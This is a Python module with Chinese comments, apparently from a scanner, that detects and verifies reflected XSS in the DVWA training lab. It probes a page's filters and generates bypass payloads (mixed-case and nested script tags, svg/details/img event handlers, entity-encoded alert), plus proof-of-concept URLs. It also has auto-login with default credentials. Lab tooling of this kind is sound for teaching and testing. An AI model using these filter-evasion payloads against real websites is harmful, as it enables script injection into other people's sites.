"""DVWA 反射型 XSS 检测 / 验证引擎。

判定标准：payload 原样出现在响应里，且属于会自动触发的事件（onerror/onload/ontoggle）
或 <script> 标签 —— 也就是说浏览器打开该 URL 会弹出 alert('haha')。

全程只做 GET 请求，payload 只调用 alert，不改页面、不读 cookie、不发外部请求。
（<img src=x> 会让浏览器多请求一次 /x 并收到 404，这是唯一副作用，说明里已标注。）
"""

from __future__ import annotations

import html
import re
import time
import urllib.parse
import uuid

import requests

from .client import LEVELS, TOKEN_RE, AuthError, TargetError, parse_cookie_string
from .console import Console

DEFAULT_TARGET = "http://127.0.0.1/vulnerabilities/xss_r/"
DEFAULT_COOKIE = "PHPSESSID=m2rf5dqfh939jj93nts9a96fi0"
PARAM = "name"
ALERT = "alert('haha')"
REFLECT_PREFIX = "你好"

# 顺序原则：副作用最小、最可能成功、最像「正常弹窗」的排前面
PAYLOADS = (
    {
        "id": "script",
        "payload": "<script>alert('haha')</script>",
        "note": "最直接，无附加请求",
    },
    {
        "id": "svg",
        "payload": "<svg onload=alert('haha')>",
        "note": "不依赖 script 标签，三个级别通吃",
    },
    {
        "id": "details",
        "payload": "<details open ontoggle=alert('haha')>",
        "note": "冷门事件，绕关键字黑名单",
    },
    {
        "id": "script-case",
        "payload": "<ScRiPt>alert('haha')</ScRiPt>",
        "note": "绕 medium 的大小写敏感替换",
    },
    {
        "id": "script-nest",
        "payload": "<scr<script>ipt>alert('haha')</script>",
        "note": "绕 medium 的 str_replace（嵌套还原）",
    },
    {
        "id": "svg-nospace",
        "payload": "<svg/onload=alert('haha')>",
        "note": "无空格写法，绕按空格切词的 WAF",
    },
    {
        "id": "img",
        "payload": '<img src=x onerror="alert(\'haha\')">',
        "note": "会额外请求一个 /x（404），无其它影响",
    },
    {
        "id": "img-entity",
        "payload": '<img src=x onerror="&#97;lert(\'haha\')">',
        "note": "HTML 实体代替 alert，绕关键字匹配的 WAF",
    },
)

WAF_HINTS = (
    "cloudflare", "sucuri", "mod_security", "modsecurity", "akamai",
    "incapsula", "imperva", "aws waf", "安全狗", "云锁", "waf", "拦截",
)


def _decode(blob: bytes) -> str:
    for encoding in ("utf-8", "gbk", "latin-1"):
        try:
            return blob.decode(encoding)
        except UnicodeDecodeError:
            continue
    return blob.decode("utf-8", "replace")


def _squash(text: str, limit: int = 200) -> str:
    return re.sub(r"\s+", " ", text).strip()[:limit]


# --------------------------------------------------------------------------
# 反射分析
# --------------------------------------------------------------------------
def analyze(body: bytes, payload: str) -> dict:
    """判断 payload 是否原样反射、是否被编码、被删成了什么样。"""
    info: dict = {
        "verbatim": False,
        "encoded": False,
        "alert_kept": False,
        "context": "",
        "verdict": "no_reflection",
        "detail": "",
    }

    raw = payload.encode("utf-8")
    at = body.find(raw)
    if at >= 0:
        info["verbatim"] = True
        window = body[max(0, at - 120):at + len(raw) + 120]
        info["context"] = _squash(_decode(window))

    info["alert_kept"] = ALERT.encode("utf-8") in body

    # 是否被 HTML 编码：看开标签有没有变成 &lt;tagname
    tag = re.match(r"<\s*([A-Za-z0-9]+)", payload)
    if tag:
        marker = b"&lt;" + tag.group(1).lower().encode("utf-8")
        if marker in body.lower():
            info["encoded"] = True
    escaped = html.escape(payload, quote=True).encode("utf-8")
    if escaped in body:
        info["encoded"] = True

    reflected = REFLECT_PREFIX.encode("utf-8") in body

    if info["verbatim"]:
        info["verdict"] = "executable"
        info["detail"] = "payload 原样反射，浏览器打开即弹窗"
    elif info["encoded"]:
        info["verdict"] = "encoded"
        info["detail"] = "payload 被 HTML 编码（htmlspecialchars），不会执行"
    elif info["alert_kept"] and reflected:
        info["verdict"] = "partial"
        info["detail"] = "alert('haha') 还在但标签被删，无法自动触发"
    elif reflected:
        info["verdict"] = "filtered"
        info["detail"] = "参数被处理过，payload 没有完整反射回来"
    else:
        info["verdict"] = "no_reflection"
        info["detail"] = "响应里找不到注入点（参数未反射 / 未登录 / 级别为 impossible）"

    return info


def poc_url(target: str, payload: str) -> str:
    """生成可以直接粘进浏览器、能看见弹窗的 URL。"""
    base = target.split("?")[0]
    return f"{base}?{PARAM}={urllib.parse.quote(payload, safe='')}"


# --------------------------------------------------------------------------
# 过滤规则分析：把「绕过方式」变成可执行的规则
# --------------------------------------------------------------------------
TAG_CANDIDATES = (
    "script", "svg", "img", "details", "body", "iframe",
    "math", "video", "marquee", "a", "input", "select",
)

# 事件候选（都能在没人点击的情况下自动触发）
HANDLER_CANDIDATES = (
    "onload", "onerror", "ontoggle", "onfocus",
    "onstart", "onanimationstart", "onpointerover",
)

KEYWORD_CANDIDATES = ("alert", "javascript:", "document.", "eval")

# (标签, 事件, 模板) —— 顺序按副作用从小到大
HANDLER_TEMPLATES = (
    ("svg", "onload", "<svg onload={expr}>"),
    ("details", "ontoggle", "<details open ontoggle={expr}>"),
    ("body", "onload", "<body onload={expr}>"),
    ("marquee", "onstart", "<marquee onstart={expr}>"),
    ("img", "onerror", '<img src=x onerror="{expr}">'),
    ("input", "onfocus", '<input autofocus onfocus="{expr}">'),
    ("video", "onerror", '<video src=x onerror="{expr}">'),
)


def _marker() -> str:
    return "DSH" + uuid.uuid4().hex[:8].upper()


def fingerprint_filter(engine: XssEngine) -> dict:
    """逐项探测目标对标签/事件/关键字的处理方式，返回规则画像。

    每个探针都带一个随机标记，用「标记是否还在 + 结构是否还在」区分三种情况：
        结构在、标记在  -> 放行
        结构没了、标记在 -> 被删掉（黑名单）
        结构在、标记变成 &lt; -> 被转义（输出编码）
    """
    profile: dict = {
        "reflected": False,
        "escape_angle": False,
        "escape_quote": False,
        "allowed_tags": [],
        "blocked_tags": [],
        "allowed_handlers": [],
        "blocked_handlers": [],
        "blocked_keywords": [],
        "case_sensitive": False,
        "single_pass": False,
        "space_sensitive": False,
        "probe_count": 0,
        "notes": [],
    }
    token = _marker()
    token_bytes = token.encode("utf-8")

    def send(value: str) -> bytes:
        body, _ = engine.session.get(value)
        profile["probe_count"] += 1
        return body

    # 0) 反射基线
    body = send(token)
    profile["reflected"] = token_bytes in body
    if not profile["reflected"]:
        profile["notes"].append(
            "参数没有反射，无法分析过滤器（未登录 / 级别为 impossible / 参数名不对）"
        )
        return profile

    # 1) 尖括号、引号是否被转义
    body = send(f"<b>{token}</b>")
    profile["escape_angle"] = f"<b>{token}</b>".encode() not in body
    body = send(f"{token}\"{token}'")
    profile["escape_quote"] = any(
        marker in body for marker in (b"&quot;", b"&#039;", b"&#39;", b"&apos;")
    )

    # 2) 逐个标签探测（用带标记的属性，避免和页面自身的 <img>/<input> 撞车）
    for tag in TAG_CANDIDATES:
        if tag == "script":
            value = f"<script>{token}</script>"
            needle = value.encode("utf-8")
        else:
            value = f"<{tag} data-dsh={token}>"
            needle = value.encode("utf-8")
        body = send(value)
        if needle.lower() in body.lower():
            profile["allowed_tags"].append(tag)
        else:
            profile["blocked_tags"].append(tag)

    # 3) 逐个事件探测
    for handler in HANDLER_CANDIDATES:
        value = f"<b {handler}=data-{token}>"
        body = send(value)
        if value.encode("utf-8").lower() in body.lower():
            profile["allowed_handlers"].append(handler)
        else:
            profile["blocked_handlers"].append(handler)

    # 4) 关键字探测（放在纯文本里，避免被标签规则影响）
    for keyword in KEYWORD_CANDIDATES:
        body = send(f"{token}{keyword}{token}")
        if keyword.encode("utf-8") not in body:
            profile["blocked_keywords"].append(keyword)

    # 5) 大小写敏感：小写被删、混写还在 -> 区分大小写
    lower_payload = f"<script>{token}</script>"
    mixed_payload = f"<ScRiPt>{token}</ScRiPt>"
    lower_kept = lower_payload.encode("utf-8") in send(lower_payload)
    mixed_kept = mixed_payload.encode("utf-8") in send(mixed_payload)
    profile["case_sensitive"] = (not lower_kept) and mixed_kept

    # 6) 是否只替换一次：嵌套写法能否还原出 <script>
    nested = f"<scr<script>ipt>{token}</script>"
    restored = f"<script>{token}</script>".encode("utf-8")
    profile["single_pass"] = restored in send(nested)

    # 7) 空格是否敏感：带空格的被删、无空格的幸存
    spaced = f"<svg onload={token}>"
    nospace = f"<svg/onload={token}>"
    spaced_ok = spaced.encode("utf-8") in send(spaced)
    nospace_ok = nospace.encode("utf-8") in send(nospace)
    profile["space_sensitive"] = (not spaced_ok) and nospace_ok

    # 8) 归纳
    if profile["escape_angle"] and not profile["allowed_tags"]:
        profile["notes"].append("尖括号被转义，标签注入不可行（属于输出编码防护）")
    if profile["case_sensitive"]:
        profile["notes"].append("过滤区分大小写 -> 混写标签如 <ScRiPt> 可绕过")
    if profile["single_pass"]:
        profile["notes"].append("过滤只替换一次 -> <scr<script>ipt> 可还原出 <script>")
    if profile["space_sensitive"]:
        profile["notes"].append("过滤按空格切词 -> <svg/onload=...> 无空格写法可绕过")
    if profile["blocked_tags"] and profile["allowed_tags"]:
        profile["notes"].append(
            "部分标签被删、部分放行 -> 属黑名单过滤，换标签即可"
        )
    if "script" in profile["blocked_tags"] and (
        "svg" in profile["allowed_tags"] or "img" in profile["allowed_tags"]
    ):
        profile["notes"].append("script 被单独拦截 -> 用不含 s-c-r-i-p-t 序列的标签")

    return profile


def build_payloads(profile: dict, alert: str = ALERT) -> list[dict]:
    """按规则画像生成 payload，顺序 = 最可能成功在前。"""
    items: list[dict] = []
    seen: set[str] = set()

    def add(pid: str, payload: str, note: str) -> None:
        if payload in seen:
            return
        seen.add(payload)
        items.append({"id": pid, "payload": payload, "note": note})

    allowed_tags = list(profile.get("allowed_tags") or [])
    allowed_handlers = list(profile.get("allowed_handlers") or [])
    blocked_handlers = list(profile.get("blocked_handlers") or [])
    keyword_blocked = "alert" in (profile.get("blocked_keywords") or [])

    # alert 关键字被拦时：属性里用 HTML 实体，script 里用 JS 转义
    attr_expr = "&#97;lert('haha')" if keyword_blocked else alert
    js_expr = "\\u0061lert('haha')" if keyword_blocked else alert

    # ① script 这条路：直接可用，或用画像里探测到的变形绕过
    script_reachable = (
        "script" in allowed_tags
        or profile.get("case_sensitive")
        or profile.get("single_pass")
    )
    if script_reachable:
        if "script" in allowed_tags:
            add("script", f"<script>{js_expr}</script>", "script 标签未被过滤")
        if profile.get("case_sensitive"):
            add("script-case", f"<ScRiPt>{js_expr}</ScRiPt>",
                "过滤区分大小写，混写绕过")
        if profile.get("single_pass"):
            add("script-nest", f"<scr<script>ipt>{js_expr}</script>",
                "过滤只替换一次，嵌套还原出 <script>")

    # ② 换标签 + 换事件
    for tag, handler, template in HANDLER_TEMPLATES:
        if allowed_tags and tag not in allowed_tags:
            continue
        if blocked_handlers and handler not in allowed_handlers:
            continue
        add(f"{tag}-{handler}", template.format(expr=attr_expr),
            f"{tag} + {handler} 自动触发")
        if profile.get("space_sensitive"):
            add(f"{tag}-{handler}-nospace",
                f"<{tag}/{handler}={attr_expr}>",
                "无空格变体，绕按空格切词的规则")

    # ③ 兜底：内置清单全部补上，保证不漏
    for item in PAYLOADS:
        add(item["id"], item["payload"], item["note"])

    return items


def describe_profile(profile: dict) -> list[tuple[str, str]]:
    """把规则画像整理成 (标签, 值) 列表，CLI 与 Web 共用。"""
    def join(values) -> str:
        return ", ".join(values) if values else "（无）"

    return [
        ("反射", "是" if profile.get("reflected") else "否"),
        ("尖括号转义", "是" if profile.get("escape_angle") else "否"),
        ("引号转义", "是" if profile.get("escape_quote") else "否"),
        ("放行标签", join(profile.get("allowed_tags"))),
        ("过滤标签", join(profile.get("blocked_tags"))),
        ("放行事件", join(profile.get("allowed_handlers"))),
        ("过滤事件", join(profile.get("blocked_handlers"))),
        ("过滤关键字", join(profile.get("blocked_keywords"))),
        ("区分大小写", "是" if profile.get("case_sensitive") else "否"),
        ("只替换一次", "是" if profile.get("single_pass") else "否"),
        ("空格敏感", "是" if profile.get("space_sensitive") else "否"),
        ("探测请求", str(profile.get("probe_count", 0))),
    ]


# --------------------------------------------------------------------------
# 会话与引擎
# --------------------------------------------------------------------------
class XssSession:
    def __init__(self, target, cookie=None, level="low", timeout=20.0,
                 delay=0.0, console=None):
        self.target = target
        self.level = level
        self.timeout = timeout
        self.delay = delay
        self.console = console or Console(color=False)
        self.cookies = parse_cookie_string(cookie)
        self.cookies["security"] = level
        self.session = requests.Session()
        # 忽略系统代理环境变量（http_proxy/https_proxy）：本机回环不该走代理
        self.session.trust_env = False
        self.session.cookies.update(self.cookies)
        self.session.headers.update({
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/120.0 Safari/537.36"
            ),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "zh-CN,zh;q=0.9",
        })
        self.request_count = 0
        self.headers: dict = {}
        self.final_url = target

    def get(self, value: str | None = None) -> tuple[bytes, float]:
        if self.delay:
            time.sleep(self.delay)
        params = {PARAM: value} if value is not None else None
        started = time.perf_counter()
        try:
            response = self.session.get(
                self.target, params=params, timeout=self.timeout, allow_redirects=True
            )
        except requests.RequestException as exc:
            raise TargetError(f"请求失败: {exc}") from exc
        elapsed = time.perf_counter() - started
        self.request_count += 1
        self.headers = dict(response.headers)
        self.final_url = response.url
        if "login.php" in response.url:
            raise AuthError("会话已失效，目标跳转回 login.php（PHPSESSID 过期）")
        return response.content, elapsed

    def warmup(self) -> bytes:
        body, _ = self.get(None)
        return body

    # -- 会话检查 / 登录 ------------------------------------------------
    def login(self, username: str = "admin", password: str = "password") -> None:
        """走 DVWA 登录流程换取有效会话。

        DVWA 的登录只往 $_SESSION 里写用户信息，不会换 PHPSESSID，
        所以同一个过期 sid 重新登录后也能复活。
        """
        login_url = urllib.parse.urljoin(self.target, "../../login.php")
        try:
            page = self.session.get(
                login_url, timeout=self.timeout, allow_redirects=True
            )
        except requests.RequestException as exc:
            raise TargetError(f"登录页请求失败: {exc}") from exc
        self.request_count += 1

        match = TOKEN_RE.search(page.text)
        if not match:
            raise AuthError("登录页未找到 user_token（页面结构不同或请求被拦截）")

        data = {
            "username": username,
            "password": password,
            "Login": "Login",
            "user_token": match.group(1),
        }
        try:
            response = self.session.post(
                login_url, data=data, timeout=self.timeout, allow_redirects=False
            )
        except requests.RequestException as exc:
            raise TargetError(f"登录请求失败: {exc}") from exc
        self.request_count += 1

        location = response.headers.get("Location", "")
        if response.status_code not in (301, 302) or "index.php" not in location:
            raise AuthError(
                "自动登录失败（用户名/密码错误，或数据库未初始化）"
            )

    def ensure_session(self, auto_login: bool = False,
                       username: str = "admin",
                       password: str = "password") -> None:
        """确认会话可用；失效且允许自动登录时，登录一次再确认。"""
        try:
            self.warmup()
            return
        except AuthError:
            if not auto_login:
                raise
        self.login(username, password)
        self.warmup()

    @property
    def xss_protection(self) -> str:
        for key, value in self.headers.items():
            if key.lower() == "x-xss-protection":
                return str(value)
        return "（未设置）"

    @property
    def waf_signature(self) -> str:
        haystack = " ".join(str(v) for v in self.headers.values()).lower()
        for marker in WAF_HINTS:
            if marker in haystack:
                return marker
        return ""


class XssEngine:
    def __init__(self, target=None, cookie=None, level="low", timeout=20.0,
                 delay=0.0, console=None, payloads=None):
        self.target = target or DEFAULT_TARGET
        self.level = level
        self.payloads = list(payloads or PAYLOADS)
        self.console = console or Console(color=False)
        self.session = XssSession(
            target=self.target,
            cookie=cookie,
            level=level,
            timeout=timeout,
            delay=delay,
            console=self.console,
        )

    def probe(self, item: dict) -> dict:
        body, elapsed = self.session.get(item["payload"])
        result = analyze(body, item["payload"])
        result.update(
            id=item["id"],
            payload=item["payload"],
            note=item["note"],
            level=self.level,
            elapsed=round(elapsed, 3),
            size=len(body),
        )
        return result

    def fingerprint(self) -> dict:
        return {
            "server": self.session.headers.get("Server", ""),
            "powered_by": self.session.headers.get("X-Powered-By", ""),
            "xss_protection": self.session.xss_protection,
            "waf": self.session.waf_signature,
            "final_url": self.session.final_url,
        }


# --------------------------------------------------------------------------
# 一站式入口（CLI / Web 共用）
# --------------------------------------------------------------------------
def _custom_payloads(args) -> list[dict]:
    """用户显式指定的 payload；返回空列表表示「交给规则画像自动生成」。"""
    custom = getattr(args, "payload", None) or []
    return [
        {"id": f"custom{index}", "payload": str(value), "note": "自定义 payload"}
        for index, value in enumerate(custom, start=1)
    ]


def run_xss(args, console: Console) -> dict:
    """按参数对象执行一次反射型 XSS 检测，返回结构化结果。"""
    level = getattr(args, "level", "low")
    target = getattr(args, "target", None) or DEFAULT_TARGET
    custom = _custom_payloads(args)

    console.kv("目标", target)
    console.kv("级别", level)
    console.kv("参数", PARAM)
    console.kv("payload 来源", "自定义" if custom else "按规则自动生成")

    entry: dict = {
        "mode": "xss",
        "level": level,
        "target": target,
        "param": PARAM,
        "vulnerable": False,
        "technique": "reflected-xss",
        "payload": "",
        "poc_url": "",
        "verdict": "",
        "results": [],
        "info": {},
        "filter": {},
        "requests": 0,
        "elapsed": 0.0,
        "error": None,
    }

    engine = XssEngine(
        target=target,
        cookie=getattr(args, "cookie", None),
        level=level,
        timeout=float(getattr(args, "timeout", 20) or 20),
        delay=float(getattr(args, "delay", 0) or 0),
        console=console,
        payloads=custom or None,
    )

    started = time.perf_counter()
    try:
        engine.session.ensure_session(
            bool(getattr(args, "auto_login", False)),
            getattr(args, "user", None) or "admin",
            getattr(args, "password", None) or "password",
        )
        entry["info"] = engine.fingerprint()
        if entry["info"]["waf"]:
            console.warn(f"响应头命中 WAF 特征: {entry['info']['waf']}")
        if entry["info"]["xss_protection"] != "（未设置）":
            console.info(f"X-XSS-Protection: {entry['info']['xss_protection']}")

        # ---- 阶段一：分析过滤规则 ----
        console.section("过滤规则分析")
        profile = fingerprint_filter(engine)
        entry["filter"] = profile
        for label, value in describe_profile(profile):
            console.kv(label, value)
        for note in profile["notes"]:
            console.info(note)

        if getattr(args, "fingerprint", False):
            console.section("只做规则分析（--fingerprint），已跳过 payload 试射")
            return entry

        # ---- 阶段二：按规则画像生成 payload ----
        payloads = custom or build_payloads(profile)
        console.section(f"反射检测（{len(payloads)} 条 payload）")
        winner: dict | None = None
        for item in payloads:
            result = engine.probe(item)
            entry["results"].append(result)

            mark = {
                "executable": "[+] 可执行",
                "encoded": "[-] 已编码",
                "partial": "[!] 部分反射",
                "filtered": "[!] 被过滤",
                "no_reflection": "[-] 未反射",
            }.get(result["verdict"], "[?]")
            console.write(
                f"  {mark:<10} {item['id']:<12} {result['detail']}"
            )
            if getattr(args, "verbose", False) and result["context"]:
                console.write(f"     上下文: {result['context'][:150]}")
            if result["verdict"] == "executable" and winner is None:
                winner = result

        if winner:
            entry["vulnerable"] = True
            entry["payload"] = winner["payload"]
            entry["verdict"] = "executable"
            entry["poc_url"] = poc_url(target, winner["payload"])
            console.section("可用于弹窗的 PoC")
            console.kv("payload", winner["payload"])
            console.kv("浏览器 URL", entry["poc_url"])
            console.warn("打开上面这个 URL 应弹出 alert('haha')；"
                         "注意浏览器里 DVWA 的 security 要和本次级别一致")
        else:
            entry["verdict"] = (
                entry["results"][0]["verdict"] if entry["results"] else "no_reflection"
            )
            console.warn("未找到可执行的反射型 XSS")
            console.info("若是 impossible 级别，服务端会 htmlspecialchars + 校验 CSRF，属正常结果")

    except (AuthError, TargetError) as exc:
        console.err(str(exc))
        entry["error"] = str(exc)
    except Exception as exc:                                   # noqa: BLE001
        # 引擎内部的意外错误不能把整个扫描带走
        console.err(f"内部错误: {type(exc).__name__}: {exc}")
        if getattr(args, "verbose", False):
            import traceback
            traceback.print_exc()
        entry["error"] = f"{type(exc).__name__}: {exc}"
    finally:
        entry["requests"] = engine.session.request_count
        entry["elapsed"] = round(time.perf_counter() - started, 2)

    return entry


def run_levels(args, console: Console) -> dict:
    """跑一个或多个级别，返回 {level: entry}。"""
    levels = list(LEVELS) if getattr(args, "level", "low") == "all" else [args.level]
    out: dict[str, dict] = {}
    for level in levels:
        console.section(f"[{level.upper()}] 反射型 XSS 检测")
        args.level = level
        out[level] = run_xss(args, console)
    return out


__all__ = [
    "DEFAULT_TARGET",
    "DEFAULT_COOKIE",
    "PARAM",
    "ALERT",
    "PAYLOADS",
    "TAG_CANDIDATES",
    "HANDLER_CANDIDATES",
    "HANDLER_TEMPLATES",
    "XssEngine",
    "XssSession",
    "analyze",
    "build_payloads",
    "describe_profile",
    "fingerprint_filter",
    "poc_url",
    "run_levels",
    "run_xss",
]
